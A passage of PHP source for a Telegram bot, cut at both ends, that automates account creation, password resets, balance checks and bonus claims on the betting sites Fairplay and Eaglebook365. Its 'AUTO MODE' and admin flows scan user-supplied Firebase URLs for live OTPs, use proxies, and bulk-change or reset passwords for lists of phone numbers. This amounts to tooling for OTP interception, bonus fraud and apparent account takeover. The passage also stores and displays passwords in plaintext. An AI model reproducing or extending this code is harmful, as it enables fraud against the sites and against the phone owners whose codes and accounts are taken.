    if (in_array($t, ['FAIRPLAY', math_font('FAIRPLAY'), '✅ FAIRPLAY', math_font('✅ FAIRPLAY')], true) || $upperPlain === 'FAIRPLAY') {
        return 'fairplay';
    }
    if (in_array($t, ['EAGLEBOOK365', math_font('EAGLEBOOK365'), '✅ EAGLEBOOK365', math_font('✅ EAGLEBOOK365')], true) || $upperPlain === 'EAGLEBOOK365') {
        return 'eaglebook365';
    }
    return null;
}

function handleMessage($msg) {
    $uid = $msg['from']['id'];
    $name = trim(($msg['from']['first_name'] ?? '') . ' ' . ($msg['from']['last_name'] ?? '')) ?: 'User';
    $username = $msg['from']['username'] ?? '';
    $chat_id = $msg['chat']['id'];
    $text = trim($msg['text'] ?? '');
    $doc = $msg['document'] ?? null;

    if ($text === '' && empty($doc['file_id'])) return;

    ensureUser($uid, $name, $username);

    // Permanent secret passcode check (persists across sleep/restart via access_unlocked.json)
    if (!isUserAccessUnlocked($uid)) {
        if ($text !== '' && trim($text) === ACCESS_PASSCODE) {
            handleSecretPasscodeInput($uid, $name, $chat_id, $text);
            return;
        }
        $curSt = getState($uid);
        if (($curSt['step'] ?? '') === 'awaiting_secret_passcode' && $text !== '') {
            handleSecretPasscodeInput($uid, $name, $chat_id, $text);
            return;
        }
        promptAccessPasscode($uid, $chat_id);
        return;
    }

    if ($text !== '' && preg_match('/^\/start/', $text)) { handleStart($uid, $name, $username, $chat_id); return; }

    if ($text !== '' && strpos($text, '/setbot ') === 0) {
        $botUser = strtolower(ltrim(trim(substr($text, 8)), '@'));
        $cfg = getOtpBotConfig($uid);
        $cfg['otp_bot_username'] = $botUser;
        saveOtpBotConfig($uid, $cfg);
        send_premium($chat_id, [['✅', null], [" OTP BOT SET: @" . $botUser, null]], mainMenuKeyboard($uid));
        return;
    }

    if ($text !== '' && strpos($text, '/setpass ') === 0) {
        $pass = trim(substr($text, 9));
        if ($pass !== '') {
            $cfg = getOtpBotConfig($uid);
            $cfg['password'] = $pass;
            saveOtpBotConfig($uid, $cfg);
            saveUserPasswords($uid, $pass, null);
            send_premium($chat_id, [['✅', null], [" PASSWORD SET: ", null], [$pass, null, 'code']], mainMenuKeyboard($uid));
        }
        return;
    }

    if ($text !== '' && in_array($text, ['/otpreg', '/otpreg off'], true)) {
        $active = ($text === '/otpreg');
        setState($uid, $active ? ['step' => 'awaiting_otp_bot_feed'] : null);
        if (!$active) clearState($uid);
        send_premium($chat_id, [
            [$active ? '🤖' : '🛑', null],
            [$active ? " OTP BOT AUTO-REG ON — FORWARD/PASTE NUMBER & OTP MESSAGES" : " OTP BOT AUTO-REG OFF", null],
        ], mainMenuKeyboard($uid));
        return;
    }

    $settings = getSettings();
    if (!empty($settings['maintenance']) && !isAdmin($uid)) {
        send_premium($chat_id, [['🛠️', null], [' MAINTENANCE MODE', null]]);
        return;
    }

    $isMenuAction = in_array($text, [
        math_font('CREATE ACCOUNT'), 'CREATE ACCOUNT',
        math_font('AUTO MODE'), 'AUTO MODE',
        math_font('MY ACCOUNTS'), 'MY ACCOUNTS',
        math_font('CHANGE PASSWORD'), 'CHANGE PASSWORD',
        math_font('CHECK BALANCE'), 'CHECK BALANCE',
        math_font('FORGET PASSWORD'), 'FORGET PASSWORD',
        math_font('FIRE BALANCE'), 'FIRE BALANCE',
        math_font('SEND OTP'), 'SEND OTP',
        math_font('CHANGE PASS'), 'CHANGE PASS',
        math_font('PASS CHANGE'), 'PASS CHANGE',
        math_font('CLAIM BONUS'), 'CLAIM BONUS',
        math_font('ADD PROXY'), 'ADD PROXY',
        math_font('REMOVE OLD PROXY'), 'REMOVE OLD PROXY',
        math_font('RESTORE ACCOUNTS'), 'RESTORE ACCOUNTS',
        math_font('RESTORE ACCHA'), 'RESTORE ACCHA',
        math_font('CANCEL'), 'CANCEL',
        '/cancel', '/create', '/auto', '/accounts', '/changepass', '/balance', '/forgetpass', '/firebalance', '/sendotp', '/adminchangepass', '/passchange', '/claimbonus', '/addproxy', '/removeproxy', '/restoreacc', '/restoreaccounts'
    ]);
    if (!checkForceJoin($uid, $isMenuAction)) {
        clearState($uid); sendJoinPrompt($chat_id); return;
    }

    if ($text === '/cancel' || mb_strtoupper($text, 'UTF-8') === 'CANCEL' || $text === math_font('CANCEL')) {
        $s = getTerminalState($uid);
        if ($s && empty($s['completed'])) { $s['cancelled'] = true; $s['completed'] = true; setTerminalState($uid, $s); renderTerminal($uid, true, true); }
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' CANCELLED.', null]], mainMenuKeyboard($uid));
        return;
    }

    $state = getState($uid);
    if ($state) {
        $step = $state['step'] ?? '';
        if ($step === 'awaiting_otp_bot_feed' && $text !== '') {
            if (handleOtpBotFeedMessage($uid, $chat_id, $msg, $text)) return;
        }
        if ($step === 'awaiting_fb_url' && !empty($doc['file_id'])) { handleFbFileInput($uid, $chat_id, $doc['file_id']); return; }

        if ($step === 'awaiting_add_proxy' && isAdmin($uid)) {
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                handleAdminAddProxyInput($uid, $chat_id, $content);
                return;
            }
            if ($text !== '') {
                handleAdminAddProxyInput($uid, $chat_id, $text);
                return;
            }
        }

        if ($step === 'awaiting_bonus_code' && isAdmin($uid) && $text !== '') {
            handleAdminBonusCodeInput($uid, $chat_id, $text);
            return;
        }

        if ($step === 'awaiting_bonus_ids' && isAdmin($uid)) {
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                handleAdminBonusIdsInput($uid, $chat_id, $content);
                return;
            }
            if ($text !== '') {
                handleAdminBonusIdsInput($uid, $chat_id, $text);
                return;
            }
        }

        if ($step === 'awaiting_bonus_passes' && isAdmin($uid)) {
            $phones = $state['bonus_phones'] ?? [];
            $bonusCode = $state['bonus_code'] ?? '';
            $site = $state['site'] ?? 'eaglebook365';
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                runAdminBulkClaimBonus($uid, $chat_id, $phones, extractPasswordsFromBulkText($content), $bonusCode, $site);
                return;
            }
            if ($text !== '') {
                runAdminBulkClaimBonus($uid, $chat_id, $phones, extractPasswordsFromBulkText($text), $bonusCode, $site);
                return;
            }
        }

        if ($step === 'awaiting_eb_pchange_ids' && isAdmin($uid)) {
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                handleAdminPassChangeIdsInput($uid, $chat_id, $content);
                return;
            }
            if ($text !== '') {
                handleAdminPassChangeIdsInput($uid, $chat_id, $text);
                return;
            }
        }

        if ($step === 'awaiting_eb_pchange_oldpass' && isAdmin($uid)) {
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                handleAdminPassChangeOldPassInput($uid, $chat_id, $content);
                return;
            }
            if ($text !== '') {
                handleAdminPassChangeOldPassInput($uid, $chat_id, $text);
                return;
            }
        }

        if ($step === 'awaiting_eb_pchange_newpass' && isAdmin($uid) && $text !== '') {
            $phones = $state['eb_pchange_phones'] ?? [];
            $oldPasses = $state['eb_pchange_old_passes'] ?? [];
            runAdminEaglebookPassChange($uid, $chat_id, $phones, $oldPasses, $text, $state['site'] ?? 'eaglebook365');
            return;
        }

        if ($step === 'awaiting_restore_bulk' && isAdmin($uid)) {
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                handleAdminRestoreInput($uid, $chat_id, $content, true);
                return;
            }
            if ($text !== '') {
                handleAdminRestoreInput($uid, $chat_id, $text, false);
                return;
            }
        }

        if ($step === 'awaiting_admin_chg_ids' && isAdmin($uid)) {
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                handleAdminChangePassIdsInput($uid, $chat_id, $content);
                return;
            }
            if ($text !== '') {
                handleAdminChangePassIdsInput($uid, $chat_id, $text);
                return;
            }
        }

        if ($step === 'awaiting_admin_chg_oldpass' && isAdmin($uid)) {
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                handleAdminChangePassOldPassInput($uid, $chat_id, $content);
                return;
            }
            if ($text !== '') {
                handleAdminChangePassOldPassInput($uid, $chat_id, $text);
                return;
            }
        }

        if ($step === 'awaiting_admin_chg_newpass' && isAdmin($uid) && $text !== '') {
            $chgPhones = $state['chg_phones'] ?? [];
            $chgOldPasses = $state['chg_old_passes'] ?? [];
            runAdminBulkChangePassword($uid, $chat_id, $chgPhones, $chgOldPasses, $text, $state['site'] ?? null);
            return;
        }

        if ($step === 'awaiting_sendotp_phones' && isAdmin($uid)) {
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                handleAdminSendOtpPhonesInput($uid, $chat_id, $content);
                return;
            }
            if ($text !== '') {
                handleAdminSendOtpPhonesInput($uid, $chat_id, $text);
                return;
            }
        }

        if ($step === 'awaiting_sendotp_fb' && isAdmin($uid)) {
            $otpPhones = $state['sendotp_phones'] ?? [];
            $valid_urls = null;
            if (!empty($doc['file_id'])) {
                $valid_urls = extractFirebaseUrlsFromFile($doc['file_id']);
                if ($valid_urls === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
                    return;
                }
            } elseif ($text !== '') {
                $valid_urls = extractFirebaseUrlsFromText($text);
            }
            if ($valid_urls !== null) {
                if (empty($valid_urls)) {
                    send_premium($chat_id, [['❌', null], [' INVALID FIREBASE URL. SEND FIREBASE OR RETRY:', null]], cancelKeyboard());
                    return;
                }
                clearState($uid);
                $scan = send_premium($chat_id, [
                    ['🔍', null], [" SCANNING " . count($valid_urls) . " FIREBASE FOR LIVE OTP...\n\n", null],
                    ["📌 URL: 0/" . count($valid_urls) . " | ⏱ 0s\n", null]
                ]);
                $scan_msg_id = $scan['result']['message_id'] ?? null;
                runAdminSendOtpFlow($uid, $chat_id, $otpPhones, $valid_urls, $scan_msg_id);
                return;
            }
        }

        if ($step === 'awaiting_firebal_phones' && isAdmin($uid)) {
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                handleAdminFireBalancePhonesInput($uid, $chat_id, $content);
                return;
            }
            if ($text !== '') {
                handleAdminFireBalancePhonesInput($uid, $chat_id, $text);
                return;
            }
        }

        if ($step === 'awaiting_firebal_fb' && isAdmin($uid)) {
            $firebalPhones = $state['firebal_phones'] ?? [];
            $valid_urls = null;
            if (!empty($doc['file_id'])) {
                $valid_urls = extractFirebaseUrlsFromFile($doc['file_id']);
                if ($valid_urls === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
                    return;
                }
            } elseif ($text !== '') {
                $valid_urls = extractFirebaseUrlsFromText($text);
            }
            if ($valid_urls !== null) {
                if (empty($valid_urls)) {
                    send_premium($chat_id, [['❌', null], [' INVALID FIREBASE URL. SEND FIREBASE OR RETRY:', null]], cancelKeyboard());
                    return;
                }
                clearState($uid);
                $scan = send_premium($chat_id, [
                    ['🔍', null], [" SCANNING " . count($valid_urls) . " FIREBASE FOR FIRE BALANCE...\n\n", null],
                    ["📌 URL: 0/" . count($valid_urls) . " | ⏱ 0s\n", null]
                ]);
                $scan_msg_id = $scan['result']['message_id'] ?? null;
                runAdminFireBalanceFlow($uid, $chat_id, $firebalPhones, $valid_urls, $scan_msg_id, $state['site'] ?? null);
                return;
            }
        }

        if ($step === 'awaiting_forget_newpass' && isAdmin($uid) && $text !== '') {
            handleAdminForgetNewPassInput($uid, $chat_id, $text);
            return;
        }

        if ($step === 'awaiting_forget_phones' && isAdmin($uid)) {
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                handleAdminForgetPhonesInput($uid, $chat_id, $content);
                return;
            }
            if ($text !== '') {
                handleAdminForgetPhonesInput($uid, $chat_id, $text);
                return;
            }
        }

        if ($step === 'awaiting_forget_fb' && isAdmin($uid)) {
            $forgetPhones = $state['forget_phones'] ?? [];
            $forgetNewPass = $state['forget_new_pass'] ?? '';
            $valid_urls = null;
            if (!empty($doc['file_id'])) {
                $valid_urls = extractFirebaseUrlsFromFile($doc['file_id']);
                if ($valid_urls === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
                    return;
                }
            } elseif ($text !== '') {
                $valid_urls = extractFirebaseUrlsFromText($text);
            }
            if ($valid_urls !== null) {
                if (empty($valid_urls)) {
                    send_premium($chat_id, [['❌', null], [' INVALID FIREBASE URL. SEND FIREBASE OR RETRY:', null]], cancelKeyboard());
                    return;
                }
                clearState($uid);
                $scan = send_premium($chat_id, [
                    ['🔍', null], [" SCANNING " . count($valid_urls) . " FIREBASE FOR FORGET PASS...\n\n", null],
                    ["📌 URL: 0/" . count($valid_urls) . " | ⏱ 0s\n", null]
                ]);
                $scan_msg_id = $scan['result']['message_id'] ?? null;
                runAdminForgetPasswordFlow($uid, $chat_id, $forgetPhones, $forgetNewPass, $valid_urls, $scan_msg_id, $state['site'] ?? null);
                return;
            }
        }

        if ($step === 'awaiting_bal_phones' && isAdmin($uid)) {
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                handleAdminBalancePhonesInput($uid, $chat_id, $content);
                return;
            }
            if ($text !== '') {
                handleAdminBalancePhonesInput($uid, $chat_id, $text);
                return;
            }
        }

        if ($step === 'awaiting_bal_passes' && isAdmin($uid)) {
            $balPhones = $state['bal_phones'] ?? [];
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                runAdminBulkBalanceCheck($uid, $chat_id, $balPhones, extractPasswordsFromBulkText($content), $state['site'] ?? null);
                return;
            }
            if ($text !== '') {
                runAdminBulkBalanceCheck($uid, $chat_id, $balPhones, extractPasswordsFromBulkText($text), $state['site'] ?? null);
                return;
            }
        }

        if ($text !== '') {
            handleStateInput($uid, $chat_id, $text, $state);
            return;
        }
    }

    if ($text === '') return;

    if ($text === math_font('CHECK BALANCE') || $text === 'CHECK BALANCE' || $text === '/balance') {
        if (isAdmin($uid)) handleAdminBalanceStart($uid, $chat_id);
        return;
    }
    if ($text === math_font('FORGET PASSWORD') || $text === 'FORGET PASSWORD' || $text === '/forgetpass') {
        if (isAdmin($uid)) handleAdminForgetStart($uid, $chat_id);
        return;
    }
    if ($text === math_font('FIRE BALANCE') || $text === 'FIRE BALANCE' || $text === '/firebalance') {
        if (isAdmin($uid)) handleAdminFireBalanceStart($uid, $chat_id);
        return;
    }
    if ($text === math_font('SEND OTP') || $text === 'SEND OTP' || $text === '/sendotp') {
        if (isAdmin($uid)) handleAdminSendOtpStart($uid, $chat_id);
        return;
    }
    if ($text === math_font('CHANGE PASS') || $text === 'CHANGE PASS' || $text === '/adminchangepass') {
        if (isAdmin($uid)) handleAdminChangePassStart($uid, $chat_id);
        return;
    }
    if ($text === math_font('PASS CHANGE') || $text === 'PASS CHANGE' || $text === '/passchange') {
        if (isAdmin($uid)) handleAdminPassChangeStart($uid, $chat_id);
        return;
    }
    if ($text === math_font('CLAIM BONUS') || $text === 'CLAIM BONUS' || $text === '/claimbonus') {
        if (isAdmin($uid)) handleAdminClaimBonusStart($uid, $chat_id);
        return;
    }
    if ($text === math_font('ADD PROXY') || $text === 'ADD PROXY' || $text === '/addproxy') {
        if (isAdmin($uid)) handleAdminAddProxyStart($uid, $chat_id);
        return;
    }
    if ($text === math_font('REMOVE OLD PROXY') || $text === 'REMOVE OLD PROXY' || $text === '/removeproxy') {
        if (isAdmin($uid)) handleAdminRemoveOldProxy($uid, $chat_id);
        return;
    }
    if ($text === math_font('RESTORE ACCOUNTS') || $text === 'RESTORE ACCOUNTS' || $text === math_font('RESTORE ACCHA') || $text === 'RESTORE ACCHA' || $text === '/restoreacc' || $text === '/restoreaccounts') {
        if (isAdmin($uid)) handleAdminRestoreStart($uid, $chat_id);
        return;
    }

    if ($text === math_font('CREATE ACCOUNT') || $text === 'CREATE ACCOUNT' || $text === '/create') {
        handleCreateStart($uid, $chat_id);
    } elseif ($text === math_font('AUTO MODE') || $text === 'AUTO MODE' || $text === '/auto') {
        handleAutoStart($uid, $chat_id);
    } elseif ($text === math_font('MY ACCOUNTS') || $text === 'MY ACCOUNTS' || $text === '/accounts') {
        handleMyAccounts($uid, $chat_id);
    } elseif ($text === math_font('CHANGE PASSWORD') || $text === 'CHANGE PASSWORD' || $text === '/changepass') {
        handleChangePasswordStart($uid, $chat_id);
    } else {
        send_premium($chat_id, [
            ['❓', null], [" UNKNOWN OPTION. USE MENU BUTTONS:", null],
        ], mainMenuKeyboard($uid));
    }
}

function sendWelcome($chat_id, $uid, $name) {
    $siteKey = getUserSelectedSite($uid);
    $siteUpper = strtoupper($siteKey);
    $parts = [
        ['👋', null], [" WELCOME, ", null], [$name, null, 'bold'], ["!\n", null],
        ['🌐', null], [" ACTIVE SITE: ", null], [$siteUpper, null, 'code'], ["\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['🚀', null], [" CREATE ACCOUNT ", null], ['—', null], [" MANUAL OTP FLOW\n", null],
        ['⚡', null], [" AUTO MODE ", null], ['—', null], [" FIREBASE SCAN + AUTO OTP + AUTO REG\n", null],
        ['💼', null], [" MY ACCOUNTS ", null], ['—', null], [" DOWNLOAD SAVED ACCOUNTS\n", null],
        ['🔑', null], [" CHANGE PASSWORD ", null], ['—', null], [" ACCOUNT & WITHDRAW PASSWORD\n", null],
        ["━━━━━━━━━━━━━━━━━━", null],
    ];
    if (WELCOME_IMAGE_URL !== '') {
        list($text, $ents) = build_parts($parts, true, true, true);
        tg('sendPhoto', [
            'chat_id'=>$chat_id,'photo'=>WELCOME_IMAGE_URL,'caption'=>$text,'caption_entities'=>$ents,
            'reply_markup'=>mainMenuKeyboard($uid),
        ]);
    } else {
        send_premium($chat_id, $parts, mainMenuKeyboard($uid));
    }
}

function handleStart($uid, $name, $username, $chat_id) {
    if (!isUserAccessUnlocked($uid)) {
        promptAccessPasscode($uid, $chat_id);
        return;
    }
    clearState($uid);
    if (!checkForceJoin($uid, true)) { sendJoinPrompt($chat_id); return; }
    sendWelcome($chat_id, $uid, $name);
}

function handleChangePasswordStart($uid, $chat_id) {
    $curr = getUserPasswords($uid);
    $accLabel = $curr['account_password'] !== '' ? $curr['account_password'] : 'NOT SET';
    $wdLabel  = $curr['withdraw_password'] !== '' ? $curr['withdraw_password'] : 'NOT SET';
    setState($uid, ['step' => 'awaiting_new_account_password']);
    send_premium($chat_id, [
        ['🔑', null], [" CHANGE PASSWORDS\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['🔐', null], [" CURRENT ACCOUNT PASS: ", null], [$accLabel, null, 'code'], ["\n", null],
        ['💳', null], [" CURRENT WITHDRAW PASS: ", null], [$wdLabel, null, 'code'], ["\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ["NAYA ACCOUNT PASSWORD BHEJEIN (YA EXISTING KEEP KARNE KE LIYE ", null], ['SKIP', null, 'code'], [" LIKHEIN):", null],
    ], cancelKeyboard());
}

function handleMyAccounts($uid, $chat_id) {
    $f = accountsFile($uid);
    if (!file_exists($f)) {
        send_premium($chat_id, [['📭', null], [' NO ACCOUNTS REGISTERED YET.', null]], mainMenuKeyboard($uid));
        return;
    }
    $rawLines = file($f);
    $uniquePhones = [];
    foreach ($rawLines as $l) {
        $parts = explode('|', trim($l));
        $ph = cleanPhone($parts[0] ?? '') ?: trim($parts[0] ?? '');
        if ($ph !== '' && !in_array($ph, $uniquePhones, true)) {
            $uniquePhones[] = $ph;
        }
    }
    $count = count($uniquePhones);
    if ($count === 0) {
        send_premium($chat_id, [['📭', null], [' NO ACCOUNTS REGISTERED YET.', null]], mainMenuKeyboard($uid));
        return;
    }
    $exportFile = DATA_DIR . '/my_accounts_' . $uid . '_' . time() . '.txt';
    file_put_contents($exportFile, implode("\n", $uniquePhones) . "\n");
    sendDocument($chat_id, $exportFile, "💼 <b>My Accounts</b> ({$count})", $uid);
    @unlink($exportFile);
    send_premium($chat_id, [
        ['💼', null], [" MY ACCOUNTS: $count\n\n", null],
        ['📄', null], [" FILE SENT ABOVE.", null],
    ], mainMenuKeyboard($uid));
}

function handleCreateStart($uid, $chat_id) {
    $curSite = getUserSelectedSite($uid);
    setState($uid, ['step' => 'awaiting_create_site']);
    send_premium($chat_id, [
        ['🌐', null], [" SELECT SITE FOR CREATE ACCOUNT\n\n", null],
        ["CURRENT SITE: ", null], [strtoupper($curSite), null, 'code'], ["\n", null],
        ["BUTTON SE SITE CHUNEIN:", null],
    ], siteSelectKeyboard($curSite));
}

function handleAutoStart($uid, $chat_id) {
    $curSite = getUserSelectedSite($uid);
    setState($uid, ['step' => 'awaiting_auto_site']);
    send_premium($chat_id, [
        ['🌐', null], [" SELECT SITE FOR AUTO MODE\n\n", null],
        ["CURRENT SITE: ", null], [strtoupper($curSite), null, 'code'], ["\n", null],
        ["BUTTON SE SITE CHUNEIN:", null],
    ], siteSelectKeyboard($curSite));
}

function handleFbFileInput($uid, $chat_id, $file_id) {
    $valid_urls = extractFirebaseUrlsFromFile($file_id);
    if ($valid_urls === null) {
        send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
        return;
    }
    if (empty($valid_urls)) {
        send_premium($chat_id, [['❌', null], [' NO VALID FIREBASE URL FOUND IN FILE. TRY AGAIN:', null]], cancelKeyboard());
        return;
    }
    $st = getState($uid) ?: [];
    $siteKey = normalizeSiteKey($st['site'] ?? getUserSelectedSite($uid));
    $accPass = $st['auto_account_password'] ?? getUserPasswords($uid)['account_password'];
    $wdPass  = $st['auto_withdraw_password'] ?? getUserPasswords($uid)['withdraw_password'];
    clearState($uid);
    $scan = send_premium($chat_id, [
        ['🔍', null], [" FAST SCANNING " . count($valid_urls) . " FIREBASE URLS...\n\n", null],
        ["📌 URL: 0/" . count($valid_urls) . " | ⏱ 0s\n", null]
    ]);
    $scan_msg_id = $scan['result']['message_id'] ?? null;
    runAutoFlow($uid, $chat_id, $valid_urls, $scan_msg_id, $accPass, $wdPass, $siteKey);
}

function handleStateInput($uid, $chat_id, $text, $state) {
    $step = $state['step'] ?? '';
    $siteKey = normalizeSiteKey($state['site'] ?? getUserSelectedSite($uid));
    $cfg = getSiteCfg($siteKey);

    if ($step === 'awaiting_create_site') {
        $chosenSite = parseSiteSelectionText($text);
        if (!$chosenSite) {
            send_premium($chat_id, [
                ['❌', null], [" PLEASE SELECT FAIRPLAY OR EAGLEBOOK365:", null],
            ], siteSelectKeyboard($siteKey));
            return;
        }
        setUserSelectedSite($uid, $chosenSite);
        setState($uid, ['step' => 'awaiting_phone', 'site' => $chosenSite]);
        send_premium($chat_id, [
            ['🌐', null], [" SITE: ", null], [strtoupper($chosenSite), null, 'code'], ["\n", null],
            ['📱', null], [" ENTER 10-DIGIT PHONE NUMBER:", null],
        ], cancelKeyboard());
        return;
    }

    if ($step === 'awaiting_auto_site') {
        $chosenSite = parseSiteSelectionText($text);
        if (!$chosenSite) {
            send_premium($chat_id, [
                ['❌', null], [" PLEASE SELECT FAIRPLAY OR EAGLEBOOK365:", null],
            ], siteSelectKeyboard($siteKey));
            return;
        }
        setUserSelectedSite($uid, $chosenSite);
        $saved = getUserPasswords($uid);
        setState($uid, [
            'step' => 'awaiting_auto_account_password',
            'site' => $chosenSite,
            'saved_account_password' => $saved['account_password'],
            'saved_withdraw_password' => $saved['withdraw_password'],
        ]);
        $accHint = $saved['account_password'] !== '' ? (" (SAVED: " . $saved['account_password'] . " — USE KE LIYE " . math_font('SKIP') . " LIKHEIN)") : "";
        send_premium($chat_id, [
            ['🌐', null], [" SITE: ", null], [strtoupper($chosenSite), null, 'code'], ["\n", null],
            ['🔑', null], [" AUTO MODE ACCOUNT PASSWORD BHEJEIN{$accHint}:", null],
        ], cancelKeyboard());
        return;
    }

    if ($step === 'awaiting_new_account_password') {
        $curr = getUserPasswords($uid);
        $isSkip = in_array(mb_strtoupper($text, 'UTF-8'), ['SKIP', 'SAME', 'KEEP'], true) || $text === math_font('SKIP');
        if ($isSkip) {
            if ($curr['account_password'] === '') {
                send_premium($chat_id, [['❌', null], [' NO SAVED ACCOUNT PASSWORD FOUND. ENTER NEW ACCOUNT PASSWORD:', null]], cancelKeyboard());
                return;
            }
            $accPass = $curr['account_password'];
        } else {
            if (strlen($text) < 4) {
                send_premium($chat_id, [['❌', null], [' PASSWORD MINIMUM 4 CHARACTERS KA HONA CHAHIYE. DUBARA BHEJEIN:', null]], cancelKeyboard());
                return;
            }
            $accPass = $text;
        }
        setState($uid, [
            'step' => 'awaiting_new_withdraw_password',
            'pending_account_password' => $accPass,
        ]);
        $wdHint = $curr['withdraw_password'] !== '' ? (" (SAVED: " . $curr['withdraw_password'] . " — USE KE LIYE " . math_font('SKIP') . " LIKHEIN)") : " (EXAMPLE: Imran@123)";
        send_premium($chat_id, [
            ['✅', null], [" ACCOUNT PASSWORD: ", null], [$accPass, null, 'code'], ["\n\n", null],
            ['💳', null], [" NAYA WITHDRAW PASSWORD BHEJEIN — ISME @ HONA ZAROORI HAI{$wdHint}:", null],
        ], cancelKeyboard());
        return;
    }

    if ($step === 'awaiting_new_withdraw_password') {
        $curr = getUserPasswords($uid);
        $isSkip = in_array(mb_strtoupper($text, 'UTF-8'), ['SKIP', 'SAME', 'KEEP'], true) || $text === math_font('SKIP');
        if ($isSkip) {
            if (!isValidWithdrawPassword($curr['withdraw_password'])) {
                send_premium($chat_id, [['❌', null], [' SAVED WITHDRAW PASSWORD VALID NAHI HAI (@ ZAROORI HAI). NAYA WITHDRAW PASSWORD BHEJEIN:', null]], cancelKeyboard());
                return;
            }
            $wdPass = $curr['withdraw_password'];
        } else {
            if (!isValidWithdrawPassword($text)) {
                send_premium($chat_id, [['❌', null], [' WITHDRAW PASSWORD ME @ HONA ZAROORI HAI (EXAMPLE: Imran@123). DUBARA BHEJEIN:', null]], cancelKeyboard());
                return;
            }
            $wdPass = $text;
        }
        $accPass = $state['pending_account_password'] ?? $curr['account_password'];
        saveUserPasswords($uid, $accPass, $wdPass);
        clearState($uid);
        send_premium($chat_id, [
            ['✅', null], [" PASSWORDS UPDATED & SAVED PERMANENTLY!\n", null],
            ["━━━━━━━━━━━━━━━━━━\n", null],
            ['🔑', null], [" ACCOUNT PASS: ", null], [$accPass, null, 'code'], ["\n", null],
            ['💳', null], [" WITHDRAW PASS: ", null], [$wdPass, null, 'code'], ["\n", null],
            ["━━━━━━━━━━━━━━━━━━", null],
        ], mainMenuKeyboard($uid));
        return;
    }

    if ($step === 'awaiting_auto_account_password') {
        $savedAcc = $state['saved_account_password'] ?? getUserPasswords($uid)['account_password'];
        $savedWd  = $state['saved_withdraw_password'] ?? getUserPasswords($uid)['withdraw_password'];
        $isSkip = in_array(mb_strtoupper($text, 'UTF-8'), ['SKIP', 'SAME', 'KEEP', 'DEFAULT'], true) || $text === math_font('SKIP');
        if ($isSkip) {
            if ($savedAcc === '') {
                send_premium($chat_id, [['❌', null], [' NO SAVED ACCOUNT PASSWORD FOUND. ENTER ACCOUNT PASSWORD:', null]], cancelKeyboard());
                return;
            }
            $accPass = $savedAcc;
        } else {
            if (strlen($text) < 4) {
                send_premium($chat_id, [['❌', null], [' PASSWORD MINIMUM 4 CHARACTERS KA HONA CHAHIYE. DUBARA BHEJEIN:', null]], cancelKeyboard());
                return;
            }
            $accPass = $text;
        }
        setState($uid, [
            'step' => 'awaiting_auto_withdraw_password',
            'site' => $siteKey,
            'auto_account_password' => $accPass,
            'saved_withdraw_password' => $savedWd,
        ]);
        $wdHint = isValidWithdrawPassword($savedWd) ? (" (SAVED: " . $savedWd . " — USE KE LIYE " . math_font('SKIP') . " LIKHEIN)") : " (EXAMPLE: Imran@123)";
        send_premium($chat_id, [
            ['✅', null], [" ACCOUNT PASSWORD: ", null], [$accPass, null, 'code'], ["\n\n", null],
